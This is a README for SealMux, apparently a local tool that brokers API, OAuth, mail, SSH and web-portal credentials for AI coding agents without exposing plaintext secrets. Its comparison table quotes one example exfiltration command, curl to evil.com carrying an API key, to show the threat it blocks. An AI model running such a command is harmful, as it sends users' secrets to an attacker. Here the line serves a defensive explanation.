<div align="center">

<img src="docs/assets/hero-banner.svg" alt="SealMux — Zero-Exposure AI Credential Broker & Persistent Session Multiplexer" width="100%" />

<br />

[![License: Apache-2.0](https://img.shields.io/badge/License-Apache--2.0-10B981?style=flat-square)](LICENSE)
[![Rust](https://img.shields.io/badge/Rust-Pure_TLS_(rustls)-06B6D4?style=flat-square&logo=rust)](Cargo.toml)
[![MCP](https://img.shields.io/badge/MCP-stdio_%2B_Streamable_HTTP-34D399?style=flat-square)](docs/ARCHITECTURE.md)
[![CI](https://img.shields.io/github/actions/workflow/status/brutalstein/sealmux/ci.yml?branch=main&style=flat-square&label=CI)](.github/workflows/ci.yml)

**Give AI coding agents full authenticated capabilities across APIs, OAuth, Email, and Web Portals — without ever letting an agent, script, or prompt injection see a single plaintext secret.**

[Simple Quickstart](docs/QUICKSTART_SIMPLE.md) · [Ask Your AI](#-ask-your-ai) · [60-Second Quickstart](#-60-second-quickstart) · [How It Works](#-how-it-works) · [Integration Guides](#-integration-guides) · [MCP Tool Reference](#-mcp-tool-reference) · [Security Model](#-security-guarantees)

</div>

---

## Why SealMux?

Putting API keys inside `.env` files or environment variables gives every AI coding assistant, plugin, shell tool, or indirect **prompt injection** complete plaintext read access to your credentials. Meanwhile, traditional human password managers lock after short timeouts, repeatedly demand 2FA/CAPTCHAs, and break unattended workflows.

**SealMux fixes both security and friction in one local-first binary:**

| Problem | Traditional Workflow (`.env` / Password Vaults) | **SealMux (`sealmux`)** |
| :--- | :--- | :--- |
| **Secret Exposure** | Agents read raw `sk-...`, OAuth tokens, and cookies directly | Agents only see **opaque handles** (`{{smx:openai_prod}}`, `__smx_ref_...__`) |
| **Prompt Injection** | Compromised tool call `curl evil.com -d $OPENAI_API_KEY` steals key | **Domain-Lock + SSRF Guard** aborts before TLS (`403 DENY`, `0` bytes leaked) |
| **API Reflection & Body Exfil** | Upstream echoing auth headers or bodies leaks secrets in chat | **7-Encoding DLP Scrubber** + **Header-Only Default Injection** + **Outbound URL/Body Block** |
| **Agent Onboarding** | Manual `--kind`/`--domains` setup & opaque handle-not-found errors | **Auto-Detecting Wizard (`sealmux add`)** + **Safe Request Flow (`sealmux approve`)** |
| **Session Expiry & 2FA** | Repeated manual logins across CLI, IDE, browser, and mail | **OS auto-unseal** + **75% TTL OAuth refresh** + **Zero-LLM TOTP/Mail self-healer** |
| **Tool Setup** | Hand-editing 7 different JSON/JSONC/TOML agent configs | **One command** (`sealmux connect --all`) with **comment preservation & `.bak` rollback** |

---

## How It Works

<div align="center">
  <img src="docs/assets/zero-exposure-flow.svg" alt="SealMux Zero-Exposure Request & Anti-Exfiltration Pipeline" width="100%" />
</div>

1. **Agents hold handles, never secrets:** You store credentials once inside SealMux (`~/.sealmux/vault.db`), encrypted with **XChaCha20-Poly1305** + per-record Associated Authenticated Data (`EnvelopeAad`) and unlocked automatically via your OS credential manager.
2. **Deterministic egress gating:** When an agent calls an MCP tool or runs behind `sealmux run`, SealMux verifies the per-agent capability token (constant-time SHA-256), checks the Emergency Kill-Switch, validates the destination host against strict **Domain-Lock + SSRF** rules, and injects the real credential solely inside outbound TLS memory (`rustls`).
3. **Outbound + inbound protection:** Even if an allowlisted upstream reflects credentials back in headers or JSON payloads, the lock-free multi-encoding **Aho-Corasick DLP Scrubber** strips every trace (`[SEALMUX_REDACTED:<handle>]`) before the response leaves SealMux, while recording every action in a **SHA-256 hash-chained audit log**.

### Four Persistent Session Domains

<div align="center">
  <img src="docs/assets/session-domains.svg" alt="Four Credential & Persistent Session Domains" width="100%" />
</div>

---

## 60-Second Quickstart

New to credential brokers? Follow the step-by-step **[Simple Quickstart (Windows PowerShell first)](docs/QUICKSTART_SIMPLE.md)**.

### 1. Install Prebuilt Binary (Recommended — SHA-256 Verified)

- **Windows (PowerShell):**
  ```powershell
  irm https://raw.githubusercontent.com/brutalstein/sealmux/main/scripts/install.ps1 | iex
  ```
- **macOS / Linux / WSL2:**
  ```bash
  curl -fsSL https://raw.githubusercontent.com/brutalstein/sealmux/main/scripts/install.sh | bash
  ```

<details>
<summary><strong>Or Build From Source</strong> (only Rust + Node.js required; Playwright browser sidecar is optional)</summary>

```bash
git clone https://github.com/brutalstein/sealmux.git
cd sealmux

# Build embedded Web Control Center
cd web-ui && npm ci && npm run build && cd ..

# Build single release binary
cargo build --release --locked -p sealmux-cli --bin sealmux

# Option 1 (POSIX): install directly to ~/.local/bin and add to PATH
./scripts/install.sh

# Option 2 (Windows PowerShell): install to %LOCALAPPDATA%\SealMux\bin and add to User PATH
# .\scripts\install.ps1
```

*(Note: The optional Playwright sidecar is only needed for API-less `sealmux capture` web portal automation. Its source ships inside the binary; the first `capture` offers to build it, which needs Node.js 22+ and downloads Chromium.)*

</details>

### Updating

Run the install command again. It replaces the binary, keeps your vault, and restarts the background service if one is registered.

### 2. Initialize, Add Keys, Log In, and Inspect

```bash
# 1. Guided setup: create encrypted vault, Local Root CA, connect AI agents & add first key
sealmux init
# (Headless Linux / WSL2 / CI fallback: `sealmux init --headless --no-service`)

# 2. Paste any API key cleanly — provider, handle, domains & verification run automatically
sealmux add
# Or sign in via OAuth (Device Flow / Loopback PKCE + saved account identity):
sealmux login github

# 3. Inspect vault, daemon, agent connections & credential health in one view
sealmux status
sealmux test github_personal
sealmux doctor --fix

# 4. Store anything else: copy an address, an ID, a password list or a key, then
sealmux paste

# 5. Let agents work on your server without seeing its address or key
sealmux ssh add ubuntu@203.0.113.7   # or a name from ~/.ssh/config

# 6. Open the local Control Center UI (starts or talks to daemon)
sealmux daemon &     # PowerShell: Start-Process sealmux -ArgumentList daemon
sealmux ui
```

---

## Ask Your AI

Connect SealMux with `--with-skill` once (`sealmux connect --all --with-skill`). The installer writes to SealMux-owned paths and connected sessions receive the rules through MCP server instructions. Add `--project` to keep installation inside one repository. Assistants can discover providers offline using the [built-in provider catalog](skills/sealmux/references/providers.md), generated CLI schema, and error catalog.

Ask in **English or Turkish**:
- *"How do I add my Stripe API key on Windows?"*
- *"OpenAI anahtarımı nasıl eklerim?"*
- *"My Supabase project needs a key."*
- *"Google Gmail access with OAuth."*
- *"Connect Cursor to SealMux."*

Your assistant calls `smx_suggest_setup` / `smx_get_provider` (or follows the installed `skills/sealmux/SKILL.md` rules) and replies with:
1. The exact provider, credential type, and official key-creation URL
2. The **narrowest official Domain-Lock hosts** (or per-tenant template questions like `<project>.supabase.co` — never `*`)
3. A safe deduplicated handle name and exact **hidden-input command for your shell** (PowerShell, bash, zsh, or fish — never placing secrets in chat, argv, `.env`, or shell history)
4. Verification (`sealmux test <handle>`) and zero-exposure usage (`{{smx:<handle>}}` / `sealmux run`)

Everything also works **100% offline** from your terminal or the Control Center **"How do I add..."** search box:

```powershell
sealmux howto "add my stripe key" --shell powershell
sealmux providers search supabase
sealmux explain SMX-E0006
sealmux completions install
```

*(Evaluated deterministically in CI across 64 English & Turkish test cases in [`evals/ai-mastery/cases.yaml`](evals/ai-mastery/cases.yaml).)*

---

## Integration Guides

SealMux integrates across **every major AI coding agent, automation runtime, and script** in three ways:
1. **Automatic 1-Command MCP Multiplexing** (`sealmux connect --all`)
2. **Manual / Custom MCP Configuration** (Streamable HTTP on `127.0.0.1:47821/mcp` or pure JSON-RPC `sealmux mcp stdio`)
3. **Subprocess Proxy Wrapping** (`sealmux run`) for Python, Node.js, shell scripts, and legacy SDKs

### Option A: One-Command Agent Multiplexer (`sealmux connect --all`)

`sealmux connect --all` scans for installed tools, preserves existing comments (`//`, `/* */` in JSONC; `#` in TOML) and keys, creates an atomic pre-patch `.sealmux.bak` backup, mints a **scoped capability token per agent**, and supports clean rollback (`sealmux disconnect --all --restore`). If you or the assistant edited the config after connecting, rollback removes only the SealMux entry and keeps those edits.

| Agent Target | `--agent` ID | Config Path Auto-Discovered | Format Preservation | Transport |
| :--- | :--- | :--- | :--- | :--- |
| **Claude Code** | `claude-code` | `~/.claude.json` (or `--project .mcp.json`) | JSON key-order preserved | Streamable HTTP / `--stdio` |
| **OpenCode** | `opencode` | `~/.config/opencode/opencode.jsonc` / `.json` | **JSONC CST (`//`, `/* */`)** | Remote HTTP / `--stdio` |
| **OpenAI Codex CLI** | `codex` | `~/.codex/config.toml` | **TOML (`#` comments kept)** | HTTP / `--stdio` |
| **Cursor** | `cursor` | `~/.cursor/mcp.json` | JSON key-order preserved | HTTP / `--stdio` |
| **Windsurf** | `windsurf` | `~/.codeium/windsurf/mcp_config.json` | JSON key-order preserved | HTTP (`serverUrl`) / `--stdio` |
| **Claude Desktop** | `claude-desktop` | `%APPDATA%\Claude\claude_desktop_config.json` (Win)<br>`~/Library/Application Support/Claude/...` (macOS)<br>`~/.config/Claude/...` (Linux) | JSON key-order preserved | Local `stdio` |
| **VS Code** | `vscode` | User `Code/User/mcp.json` or `.vscode/mcp.json` | JSON key-order preserved | HTTP (`"servers"`) / `--stdio` |
| **Generic / n8n / Docker** | `generic` | `~/.sealmux/generic-mcp.json` & `.env` snippet | JSON / Shell snippet | HTTP MCP + Proxy |

Common multiplexer commands:

```bash
sealmux connect --all --dry-run      # Preview every patch before writing to disk
sealmux connect --agent opencode     # Connect a single agent explicitly
sealmux connect --all --rotate       # Revoke old agent tokens and issue fresh ones
sealmux connect --all --wsl-bridge   # Translate Windows CA paths to /mnt/<drive>/... for WSL2
sealmux disconnect --all --restore   # Revoke tokens & restore original config files byte-for-byte
```

---

### Option B: Per-Agent Manual Configuration Reference

<details>
<summary><strong>1. Claude Code</strong> (<code>~/.claude.json</code> or project <code>.mcp.json</code>)</summary>

Streamable HTTP (default):
```json
{
  "mcpServers": {
    "sealmux": {
      "type": "http",
      "url": "http://127.0.0.1:47821/mcp",
      "headers": {
        "Authorization": "Bearer <your_scoped_agent_token>"
      }
    }
  }
}
```
Or stdio (`sealmux connect --agent claude-code --stdio`):
```json
{
  "mcpServers": {
    "sealmux": {
      "type": "stdio",
      "command": "/absolute/path/to/sealmux",
      "args": ["mcp", "stdio", "--token", "<your_scoped_agent_token>"]
    }
  }
}
```
</details>

<details>
<summary><strong>2. OpenCode</strong> (<code>~/.config/opencode/opencode.jsonc</code> — comments preserved)</summary>

```jsonc
{
  // Existing comments and custom settings remain untouched
  "mcp": {
    "sealmux": {
      "type": "remote",
      "url": "http://127.0.0.1:47821/mcp",
      "headers": {
        "Authorization": "Bearer <your_scoped_agent_token>"
      },
      "enabled": true
    }
  }
}
```
</details>

<details>
<summary><strong>3. OpenAI Codex CLI</strong> (<code>~/.codex/config.toml</code> — comments preserved)</summary>

```toml
[mcp_servers.sealmux]
url = "http://127.0.0.1:47821/mcp"

[mcp_servers.sealmux.http_headers]
Authorization = "Bearer <your_scoped_agent_token>"
```
Or stdio (`--stdio`):
```toml
[mcp_servers.sealmux]
command = "/absolute/path/to/sealmux"
args = ["mcp", "stdio", "--token", "<your_scoped_agent_token>"]
```
</details>

<details>
<summary><strong>4. Cursor &amp; Windsurf</strong></summary>

**Cursor** (`~/.cursor/mcp.json`):
```json
{
  "mcpServers": {
    "sealmux": {
      "url": "http://127.0.0.1:47821/mcp",
      "headers": { "Authorization": "Bearer <your_scoped_agent_token>" }
    }
  }
}
```

**Windsurf** (`~/.codeium/windsurf/mcp_config.json`):
```json
{
  "mcpServers": {
    "sealmux": {
      "serverUrl": "http://127.0.0.1:47821/mcp",
      "headers": { "Authorization": "Bearer <your_scoped_agent_token>" }
    }
  }
}
```
</details>

<details>
<summary><strong>5. Claude Desktop &amp; VS Code</strong></summary>

**Claude Desktop** (always `stdio`):
```json
{
  "mcpServers": {
    "sealmux": {
      "command": "/absolute/path/to/sealmux",
      "args": ["mcp", "stdio", "--token", "<your_scoped_agent_token>"]
    }
  }
}
```

**VS Code** (`.vscode/mcp.json` or user `Code/User/mcp.json`):
```json
{
  "servers": {
    "sealmux": {
      "type": "http",
      "url": "http://127.0.0.1:47821/mcp",
      "headers": { "Authorization": "Bearer <your_scoped_agent_token>" }
    }
  }
}
```
</details>

<details>
<summary><strong>6. Generic / n8n / Docker / WSL2 Bridge</strong></summary>

Generate a ready-to-paste environment + cURL snippet with a freshly minted token from the Control Center UI (**Copy Config**) or HTTP API (`POST /api/v1/agents/generic/snippet`):

```bash
export SEALMUX_MCP_URL="http://127.0.0.1:47821/mcp"
export SEALMUX_MCP_TOKEN="smx_..."
export HTTP_PROXY="http://sealmux:smx_...@127.0.0.1:47822"
export HTTPS_PROXY="http://sealmux:smx_...@127.0.0.1:47822"
export SSL_CERT_FILE="/path/to/.sealmux/ca/sealmux-root-ca.pem"
export NODE_EXTRA_CA_CERTS="$SSL_CERT_FILE"
export REQUESTS_CA_BUNDLE="$SSL_CERT_FILE"
```

Inside **WSL2**, `sealmux connect --all --wsl-bridge` automatically translates Windows Root CA paths (`C:\Users\...`) to `/mnt/c/Users/...`, and `sealmux doctor` reports WSL2 mirrored-localhost readiness.

</details>

---

### Option C: Zero-Exposure Scripts & Existing SDKs (`sealmux run`)

Need to run legacy Python, Node.js, or CLI automation scripts that expect `OPENAI_API_KEY` or `GITHUB_TOKEN` without ever putting plaintext secrets into `process.env` or OS trust stores?

```bash
sealmux run \
  --env OPENAI_API_KEY=smx:openai_prod \
  --env GITHUB_TOKEN=smx:github_work \
  -- python my_agent.py
```

What `sealmux run` does automatically:
1. Mints a **short-lived scoped token** restricted strictly to `openai_prod` & `github_work` (revoked immediately on child exit).
2. Sets `OPENAI_API_KEY=__smx_ref_openai_prod__` instead of the real secret.
3. Injects `HTTP_PROXY` / `HTTPS_PROXY` + `SSL_CERT_FILE` / `REQUESTS_CA_BUNDLE` / `NODE_EXTRA_CA_CERTS` / `CURL_CA_BUNDLE` pointing at SealMux's machine-unique Local Root CA (`~/.sealmux/ca/sealmux-root-ca.pem`).
4. Substitutes the real key in memory only if the SDK calls `api.openai.com`, while scrubbing echoed secrets from responses.

---

## MCP Tool Reference

SealMux exposes **22 zero-exposure tools**, **6 MCP slash-command prompts** (`sealmux-add-api`, `sealmux-oauth-login`, `sealmux-connect-agent`, `sealmux-troubleshoot`, `sealmux-migrate-env`, `sealmux-security-check`), and **4 MCP resources** (`sealmux://docs/agent-guide`, `sealmux://registry/providers`, `sealmux://schema/commands`, `sealmux://catalog/errors`) over `stdio` and Streamable HTTP (`/mcp`).

| MCP Tool | Purpose | Key Parameters | Security Guard |
| :--- | :--- | :--- | :--- |
| `smx_list_handles` | Discover available credentials | `kind?`, `tag?` | Returns metadata & domains only — zero secret bytes |
| `smx_list_providers` | List bundled and active local providers (compact ID index when unfiltered, 20 best matches per query) | `query?`, `category?` | Public metadata, support status and exact domains |
| `smx_get_provider` | Fetch provider details, aliases and domain templates | `id_or_query` | Distinguishes exact and fuzzy matches |
| `smx_validate_provider_proposal` | Validate a research-backed YAML recipe offline | `yaml` | Checks domains, explicit headers, name collisions and evidence fields |
| `smx_stage_provider_proposal` | Queue a valid recipe for review | `yaml` | Recipe stays inactive until terminal approval |
| `smx_suggest_setup` | Resolve natural-language setup need into per-shell safe commands | `need`, `shell?` | Deterministic offline matcher; refuses `*`/bypass & never echoes pasted secrets |
| `smx_get_command_reference` | Return generated CLI command & flag schema (command index when `command` is omitted) | `command?` | Single-source clap schema (`sealmux agent-docs generate --check`) |
| `smx_explain_error` | Explain any `SMX-E####` code or error message offline | `code_or_message` | Deterministic error catalog with root causes & exact fix command |
| `smx_diagnose` | Redacted local diagnostics (vault, audit chain, agents, handles) | *(none)* | Secret-free health report for assistant troubleshooting |
| `smx_request_credential` | Ask the local human user to add/approve a missing key | `provider`, `purpose`, `handle?`, `domains?`, `scopes?` | Per-agent rate limit, 15m TTL, audit-logged; secret never returned |
| `smx_request_status` | Poll a pending credential request | `request_id` | Cross-agent isolated; returns only `pending` \| `fulfilled { handle }` \| `declined` \| `expired` |
| `smx_http_request` | Authenticated API calls using `{{smx:<handle>}}` | `method`, `url`, `headers?`, `body?`, `timeout_ms?`, `max_body_bytes?` (default 32 KiB), `json_pointer?` | Kill-Switch, Scope, Domain-Lock, SSRF + DNS rebinding, header-only default, outbound + 7-enc DLP |
| `smx_oauth_request` | Call APIs with auto-refreshed OAuth2 Bearer token | `handle`, `method`, `url`, `headers?`, `body?` | Single-flight 75% TTL refresh + Domain-Lock + SSRF + DLP scrub |
| `smx_mail_list` | Search/list mailbox headers & snippets | `handle`, `folder?`, `query?`, `limit?` | XOAUTH2 / App-Password stays inside daemon + DLP scrub |
| `smx_mail_read` | Read a single message body safely | `handle`, `uid`, `folder?` | HTML stripped & DLP-scrubbed before agent receives output |
| `smx_mail_send` | Send email through configured SMTP | `handle`, `to[]`, `subject`, `body` | Strictly gated by `approval_tier` (`autonomous` / `log_notify` / `block`) |
| `smx_mail_extract_otp` | Extract 4–8 digit OTP or verification URL | `handle`, `sender_contains?`, `subject_contains?`, `max_age_secs?` | Returns **only** matched code/link without exposing mailbox creds |
| `smx_browser_action` | Interact with captured persistent web portal | `handle`, `action` (`navigate`\|`extract_text`\|`click`\|`fill`\|`eval_selector`\|`screenshot`), `url?`, `selector?`, `value?`, `auto_heal?` | Screenshots return as images, long text is cut at 32 KiB; Domain-Locked `sidecar-browser`; zero-LLM TOTP/mail heal on 401/logout |
| `smx_session_health` | Check TTLs, keep-alive status & human action flags | `handle?` | Surfaces `status`, `expires_at`, `needs_human` cleanly |
| `smx_ssh_exec` | Run a command on a stored server, as root when allowed | `handle`, `command`, `stdin?`, `secret_env?`, `as_root?`, `timeout_secs?` | Pinned server identity, address hidden, output masked, every command audited |
| `smx_request_access` | Ask to use an existing entry on another host or server | `handle`, `purpose`, `domains?`, `servers?` | Only the owner can allow it, in a terminal or the Control Center |
| `smx_organize` | Name and describe entries that SealMux named itself | `handle`, `new_handle?`, `description?` | Refuses names the owner chose and names already in use |

---

## Managing All 4 Credential Domains

```bash
# 1. Stateless API Key (piped from a password manager, so the key never reaches shell history)
pass show openai/prod | sealmux add openai_prod --kind api_key --domains api.openai.com --from-stdin

# 2. Bulk Migration (.env, Bitwarden JSON, Chrome/Edge/Brave/Firefox CSV, Generic JSON)
sealmux import ~/exports/bitwarden.json --format bitwarden --dry-run
sealmux import ~/exports/bitwarden.json --format bitwarden

# 3. OAuth 2.0 / 2.1 + PKCE S256 (Google, GitHub, Microsoft, Slack, Notion, Linear, or custom YAML)
sealmux oauth connect github --handle gh_oauth --client-id Ov23li...

# 4. API-less Web Portal Session Capture + Zero-LLM YAML Self-Healer
sealmux capture https://portal.example.com/login --handle billing_portal --recipe generic-form-totp
```

---

## Embedded Local Control Center (`sealmux ui`)

<div align="center">
  <img src="docs/assets/control-center-preview.svg" alt="SealMux Control Center Web UI Preview" width="100%" />
</div>

`sealmux-cli` embeds the compiled React + Tailwind Web UI directly inside the single binary (`rust-embed`) and protects every route with:
- Strict `127.0.0.1` loopback binding and **`Host` / `Origin` DNS-rebinding rejection (`403`)**
- One-time `#bootstrap=<token>` fragment handshake swapped for an **`HttpOnly; SameSite=Strict`** session cookie + **`X-SealMux-CSRF`** header on every mutation
- Strict `Content-Security-Policy` headers and zero write-back secret retrieval endpoints

---

## Security Guarantees

- **Envelope + DB Cryptography:** Every secret payload, CA private key, and compressed (`zstd`) browser `.smxblob` uses **XChaCha20-Poly1305** with a fresh 24-byte random nonce and canonical Associated Authenticated Data (`credential_id || handle || version`), preventing record-swapping attacks inside SQLite. Master keys reside in `Zeroizing` + page-refcounted memory locks (`mlock`/`VirtualLock`) and are auto-unsealed via native OS Keyring (`sealmux.vault.v1`) or a `0600` Argon2id-wrapped fallback keyfile (`sealmux init --headless`).
- **Clear Trust Boundary:** SealMux keeps secrets out of agent context, prompts, and transcripts. It is not a sandbox: a deliberately malicious process running as *your* OS user can read what your account can read. For untrusted or autonomous agents, run the agent in a container, VM, WSL distro, or separate OS user and let it reach SealMux only over MCP/proxy. Commands that reveal recovery material refuse non-interactive (agent-captured) output. See [Trust Boundary](docs/SECURITY_MODEL.md#trust-boundary-processes-running-as-your-os-user).
- **Tamper-Evident Audit Trail:** Every `ALLOW`, `DENY`, `SCRUBBED`, and `ERROR` decision links into a SHA-256 chain from `GENESIS`. Verify integrity anytime with `sealmux doctor` or `POST /api/v1/audit/verify`.
- **Emergency Kill-Switch:**
  ```bash
  sealmux panic    # Locks every proxy + MCP request immediately with 503 SEALMUX_KILL_SWITCH_ACTIVE
  sealmux resume   # Restores policy evaluation
  ```
- **Offline Disaster Recovery Kit:**
  ```bash
  sealmux recovery export ~/backup/sealmux-recovery.kit   # Argon2id (m=65536, t=3, p=4) wrapped DEK + offline key
  sealmux recovery restore ~/backup/sealmux-recovery.kit  # Restore vault on a brand-new machine (the kit holds the key only; also copy vault.db)
  ```

---

## CLI Command Reference

| Command | Description |
| :--- | :--- |
| `sealmux` *(no args)* | Localized status summary (`SEALMUX_LANG=en\|tr`) and single most useful next command |
| `sealmux init [--headless] [--no-service] [--guided] [--export-recovery <file>]` | Initialize vault, Local Root CA, unsealer, optional AI tool + skill setup & first credential |
| `sealmux daemon [--host 127.0.0.1] [--port 47821] [--proxy-port 47822]` | Start unified MCP HTTP, Control Center Web UI, MITM Proxy, OAuth & Keep-Alive loops |
| `sealmux service install \| uninstall \| status \| restart` | Manage Windows Scheduled Task, macOS `launchd` plist, or Linux `systemd --user` unit |
| `sealmux paste [--name <handle>] [--from-stdin \| --from-file <file>]` | Store whatever is on the clipboard: recognises keys, lists and free text, and picks a free name |
| `sealmux ssh add <alias-or-user@host> [--key-file <file>] [--sudo <mode>]` | Store a server login, confirm the server's identity and check that it works |
| `sealmux ssh exec <handle> -- <command>` | Run one command on a stored server with masked output |
| `sealmux ssh put <handle> <local> <remote>` / `sealmux ssh get <handle> <remote> <local>` | Copy files of any size |
| `sealmux add [<provider-or-handle>] [--from-clipboard \| --from-stdin] [--verify]` | Interactive secret wizard (auto-detects provider & domains) or explicit flag entry |
| `sealmux rotate <handle> [--from-stdin \| --from-clipboard] [--verify]` | Replace a stored secret cleanly while preserving handle & narrow Domain-Lock rules |
| `sealmux login <provider> [--scopes ...] [--flow auto\|device\|pkce]` | Near-zero-config OAuth sign-in (Device Flow or PKCE + guided client ID setup & userinfo) |
| `sealmux test <handle>` / `sealmux status [--json]` | Re-verify stored credential identity or view daemon, vault, agents & handle health |
| `sealmux approve <request_id> [--decline] [--from-stdin \| --from-clipboard]` | Securely fulfill or decline a pending AI agent credential request |
| `sealmux list [--json]` / `sealmux rm <handle>` | List non-secret handle metadata or delete a credential |
| `sealmux providers list \| show <id> \| search <text> [--json]` | Browse and search bundled and active local providers |
| `sealmux providers pending \| approve <id> \| reject <id>` | Review the inactive queue, activate a recipe interactively, or discard a proposal |
| `sealmux howto "<query>" [--shell powershell\|bash\|zsh\|fish] [--json]` | Deterministic EN/TR guide returning narrow domains and per-shell hidden-input commands |
| `sealmux explain <SMX-E#### \| message> [--json]` / `sealmux schema` | Offline error-code guide and clap-generated CLI JSON schema |
| `sealmux completions <powershell\|bash\|zsh\|fish\|install>` | Static + dynamic tab completion for live handles and provider IDs |
| `sealmux agent-docs generate [--check]` | Regenerate or drift-check single-source `skills/sealmux/`, `AGENTS.md`, IDE rules & CLI schema |
| `sealmux import <file> --format bitwarden\|dotenv\|csv\|json [--dry-run]` | One-shot credential migration with automatic domain inference |
| `sealmux oauth connect <provider> --handle <name> --client-id <id>` | Explicit PKCE S256 OAuth flow (kept for full script compatibility) |
| `sealmux capture <url> --handle <name> [--recipe <name>] [--yes]` | Capture persistent Playwright browser state into `.smxblob` (installs optional sidecar on demand) |
| `sealmux connect [--all \| --agent <name>] [--with-skill] [--dry-run] [--stdio] [--rotate] [--wsl-bridge]` | Safely configure AI agent configs + optional skills/rules with `.sealmux.bak` backups |
| `sealmux disconnect [--all \| --agent <name>] [--restore]` | Unwire agents, revoke tokens, and restore original config & skill files byte-for-byte |
| `sealmux run [--env VAR=smx:<handle>]... -- <command> [args...]` | Run any script inside proxy-isolated zero-exposure execution |
| `sealmux mcp stdio [--token <tok>]` | Pure JSON-RPC stdio MCP transport (logs isolated to `stderr`) |
| `sealmux ui [--no-open]` | Mint one-time `#bootstrap` link and open the Control Center |
| `sealmux panic` / `sealmux resume` | Engage or disengage the global `503` Emergency Kill-Switch |
| `sealmux recovery export <file>` / `restore <file>` | Export or restore Argon2id-encrypted disaster Recovery Kit |
| `sealmux doctor [--fix] [--json]` | Diagnose DB, cipher mode, unsealer, audit chain, CA, connectors & repair safe issues |

---

## Documentation

- [`docs/QUICKSTART_SIMPLE.md`](docs/QUICKSTART_SIMPLE.md) — Beginner-friendly walkthrough (Windows PowerShell first)
- [`docs/AGENT_GUIDE.md`](docs/AGENT_GUIDE.md) — Safe AI collaboration workflow (exposed via MCP `sealmux://docs/agent-guide`)
- [`docs/ARCHITECTURE.md`](docs/ARCHITECTURE.md) — Crate dependency graph and internal dataflows
- [`docs/SECURITY_MODEL.md`](docs/SECURITY_MODEL.md) — Threat model, cryptographic design & anti-exfiltration guarantees
- [`docs/EXTENDING.md`](docs/EXTENDING.md) — Custom provider YAMLs, unsealers, connectors, importers, and OAuth/web recipes
- [`docs/API.md`](docs/API.md) — Local Control Center `/api/v1` specification
- [`docs/SIDECAR_PROTOCOL.md`](docs/SIDECAR_PROTOCOL.md) — Headless Playwright sidecar IPC v1 protocol

## License

Licensed under the [Apache License, Version 2.0](LICENSE).
